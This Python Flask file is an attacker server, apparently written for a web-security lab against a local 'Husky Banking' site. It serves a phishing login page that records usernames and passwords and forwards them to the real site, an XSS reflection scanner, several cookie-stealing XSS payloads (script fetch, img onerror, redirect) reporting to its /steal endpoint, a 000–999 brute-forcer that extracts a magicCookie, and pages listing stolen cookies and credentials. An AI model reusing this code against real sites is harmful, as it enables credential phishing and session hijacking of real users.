from flask import Flask, render_template, request, redirect
import os
from datetime import datetime

app = Flask(__name__)

CREDENTIALS_FILE = 'harvested_credentials.txt'

@app.route("/", methods=['GET', 'POST'])
def handle_login():
    """Handle login form submission and harvest credentials"""
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        if username and password:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(CREDENTIALS_FILE, 'a') as f:
                f.write(f"{timestamp} - Username: {username}, Password: {password}\n")
        print(f"Received credentials - Username: {username}, Password: {password}")
    
        return redirect("http://127.0.0.1:5001/", code=307)
    return render_template('Husky_Banking.html')

@app.route('/transfer')
def transfer():
    return render_template('transfer.html')

@app.route('/find_xss')
def find_xss():
    return '''
    <!DOCTYPE html>
    <html>
    <body>
        <h1>Find XSS Vulnerability</h1>
        
        <script>
        function testEndpoint(endpoint, paramName) {
            // Test payload that will visually confirm reflection
            const testPayload = "<h1 style='color:red'>XSS_WORKING_" + paramName + "</h1>";
            const encodedPayload = encodeURIComponent(testPayload);
            
            const iframe = document.createElement('iframe');
            iframe.src = 'http://127.0.0.1:5001' + endpoint + paramName + '=' + encodedPayload;
            iframe.style.width = '800px';
            iframe.style.height = '200px';
            iframe.style.border = '2px solid blue';
            iframe.onload = function() {
                console.log('Tested:', endpoint + paramName);
            };
            document.body.appendChild(iframe);
        }
        
        // Test common endpoints
        const tests = [
            ['/search?', 'q'],
            ['/search?', 'query'],
            ['/profile?', 'name'],
            ['/user?', 'username'],
            ['/comment?', 'text'],
            ['/post?', 'content'],
            ['/?', 'username'],
            ['/login?', 'username'],
            ['/contact?', 'message']
        ];
        
        tests.forEach(test => {
            testEndpoint(test[0], test[1]);
        });
        </script>
    </body>
    </html>
    '''

@app.route('/xss')
def xss():
    return '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>XSS Cookie Stealer</title>
    </head>
    <body>
        <h1>XSS Attack - Stealing Q6cookie</h1>
        
        <!-- Method 1: Direct script execution with proper encoding -->
        <h3>Stealing Q6cookie via Search Endpoint</h3>
        <iframe src="http://127.0.0.1:5001/search?q=%3Cscript%3Efetch%28%27http%3A%2F%2Flocalhost%3A5000%2Fsteal%3Fq6cookie%3D%27%20%2B%20btoa%28document.cookie%29%29%3B%3C%2Fscript%3E" 
                width="800" height="300" style="border: 2px solid red;"></iframe>
        
        <!-- Method 2: Multiple encoding approaches -->
        <h3>Alternative Methods</h3>
        <script>
        function launchAttacks() {
            const payloads = [
                // Base64 encoded to avoid filtering
                '<script>fetch("http://localhost:5000/steal?cookie="+btoa(document.cookie))</script>',
                
                // Image-based exfiltration
                '<img src=x onerror="this.src=\\'http://localhost:5000/steal?img=\\'+btoa(document.cookie)">',
                
                // Simple redirect
                '<script>window.location=\\"http://localhost:5000/steal?redirect=\\"+encodeURIComponent(document.cookie)</script>'
            ];
            
            payloads.forEach((payload, index) => {
                const iframe = document.createElement('iframe');
                iframe.src = 'http://127.0.0.1:5001/search?q=' + encodeURIComponent(payload);
                iframe.style.width = '800px';
                iframe.style.height = '200px';
                iframe.style.border = '1px solid green';
                iframe.style.margin = '10px';
                document.body.appendChild(iframe);
            });
        }
        </script>
        <button onclick="launchAttacks()">Launch All Attack Vectors</button>
        
        <br><br>
        <div style="background: #f0f0f0; padding: 10px;">
            <h4>Debug Information:</h4>
            <p>• Check <a href="/cookies" target="_blank">/cookies</a> for stolen cookies</p>
            <p>• Check browser console for errors</p>
            <p>• Ensure you're logged into Husky Banking in the same browser</p>
        </div>
    </body>
    </html>
    '''

@app.route('/magic')
def magic_attack():
    html = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Finding Magic Number...</title>
        <style>
            body { font-family: Arial; padding: 20px; }
            #status { margin: 20px 0; font-weight: bold; }
            #log { 
                height: 400px; 
                overflow-y: scroll; 
                border: 1px solid #ccc; 
                padding: 10px;
                font-family: monospace;
                font-size: 12px;
            }
        </style>
    </head>
    <body>
        <h1>Searching for Magic Number...</h1>
        <div id="status">Status: Starting search...</div>
        <div id="log"></div>
        
        <script>
            let logDiv = document.getElementById('log');
            let statusDiv = document.getElementById('status');
            let foundMagic = false;
            let testedCount = 0;
            
            function log(message) {
                logDiv.innerHTML += message + '<br>';
                logDiv.scrollTop = logDiv.scrollHeight;
            }
            
            function tryMagicNumber(num) {
                if (foundMagic) return;
                
                let magicStr = num.toString().padStart(3, '0');
                let payload = magicStr + '<script>window.parent.postMessage("FOUND:' + magicStr + ':" + document.cookie, "*")</s' + 'cript>';
                
                let iframe = document.createElement('iframe');
                iframe.style.display = 'none';
                iframe.name = 'test_' + magicStr;
                iframe.src = 'http://localhost:5001/Q7?moneyAmount=' + encodeURIComponent(payload);
                
                document.body.appendChild(iframe);
                
                setTimeout(() => {
                    if (!foundMagic && iframe.parentNode) {
                        document.body.removeChild(iframe);
                    }
                    
                    testedCount++;
                    if (testedCount % 50 === 0) {
                        statusDiv.innerHTML = 'Tested: ' + testedCount + ' / 1000';
                        log('Tested: ' + testedCount + ' numbers so far...');
                    }
                }, 500);
            }
            
            window.addEventListener('message', function(event) {
                if (event.data.startsWith('FOUND:') && !foundMagic) {
                    foundMagic = true;
                    let parts = event.data.split(':');
                    let magicNum = parts[1];
                    let cookies = parts[2];
                    
                    statusDiv.innerHTML = 'SUCCESS! Magic number found: ' + magicNum;
                    statusDiv.style.color = 'green';
                    log('================================');
                    log('MAGIC NUMBER: ' + magicNum);
                    log('COOKIES: ' + cookies);
                    log('================================');
                    
                    let match = cookies.match(/magicCookie=([^;]+)/);
                    if (match) {
                        log('');
                        log('magicCookie value: ' + match[1]);
                        log('');
                        alert('Magic number: ' + magicNum + '\\n\\nmagicCookie: ' + match[1]);
                    }
                    
                    let allIframes = document.querySelectorAll('iframe');
                    allIframes.forEach(iframe => {
                        if (iframe.parentNode) {
                            document.body.removeChild(iframe);
                        }
                    });
                }
            });
            
            function searchForMagic() {
                log('Starting parallel search from 000 to 999...');
                log('Testing 10 numbers at a time...');
                
                let batchSize = 10;
                let currentBatch = 0;
                
                function sendBatch() {
                    if (foundMagic) return;
                    
                    let start = currentBatch * batchSize;
                    let end = Math.min(start + batchSize, 1000);
                    
                    for (let i = start; i < end; i++) {
                        tryMagicNumber(i);
                    }
                    
                    currentBatch++;
                    
                    if (end < 1000) {
                        setTimeout(sendBatch, 100);
                    } else {
                        setTimeout(() => {
                            if (!foundMagic) {
                                statusDiv.innerHTML = 'Search complete. Magic number not found.';
                                statusDiv.style.color = 'red';
                                log('Search complete. No magic number found.');
                            }
                        }, 5000);
                    }
                }
                
                sendBatch();
            }
            
            searchForMagic();
        </script>
    </body>
    </html>
    """
    return html

@app.route('/steal')
def steal_cookie():
    """Capture stolen cookies"""
    cookie = request.args.get('cookie', '')
    if cookie:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open('stolen_cookies.txt', 'a') as f:
            f.write(f"{timestamp} - Cookie: {cookie}\n")
        print(f"Stolen cookie: {cookie}")
    return "OK"

@app.route('/cookies')
def show_cookies():
    """Display stolen cookies"""
    cookies = []
    if os.path.exists('stolen_cookies.txt'):
        with open('stolen_cookies.txt', 'r') as f:
            cookies = f.readlines()
    
    cookies.reverse()
    
    html_content = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Stolen Cookies</title>
    </head>
    <body>
        <h1>Stolen Cookies</h1>
        <div class="count">Total cookies captured: {len(cookies)}</div>
    """
    
    if cookies:
        for cookie in cookies:
            html_content += f'<div class="cookie">{cookie.strip()}</div>'
    else:
        html_content += '<div class="empty">No cookies stolen yet.</div>'
    
    html_content += """
        </div>
    </body>
    </html>
    """
    return html_content

@app.route('/secrets')
def secrets():
    """Display harvested credentials"""
    credentials = []
    if os.path.exists(CREDENTIALS_FILE):
        with open(CREDENTIALS_FILE, 'r') as f:
            credentials = f.readlines()
    
    credentials.reverse()
    
    html_content = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Harvested Credentials</title>
    </head>
    <body>
        <div class="container">
            <h1>Harvested Credentials</h1>
            <div class="count">Total credentials captured: {len(credentials)}</div>
    """
    
    if credentials:
        for credential in credentials:
            html_content += f'<div class="credential">{credential.strip()}</div>'
    else:
        html_content += '<div class="empty">No credentials harvested yet.</div>'
    
    html_content += """
        </div>
    </body>
    </html>
    """
    return html_content

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=5000, debug=True)